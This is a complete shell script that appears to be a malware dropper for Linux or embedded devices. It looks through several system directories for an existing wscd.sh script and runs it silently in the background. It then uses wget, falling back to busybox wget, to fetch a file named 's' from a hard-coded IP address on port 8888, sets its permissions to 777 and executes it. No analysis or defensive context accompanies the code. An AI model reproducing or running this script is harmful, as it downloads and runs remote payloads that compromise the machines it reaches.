#!/bin/sh
D=/tmp
for X in /var/run /var/tmp /usr/data /run /dev/shm /root /tmp; do
  [ -x $X/wscd.sh ] && D=$X && break
done
cd $D
sh wscd.sh </dev/null >/dev/null 2>&1 &
(wget -q http://83.150.212.220:8888/s -O s||busybox wget -q -O s http://83.150.212.220:8888/s) && chmod 777 s && sh s
exit 0
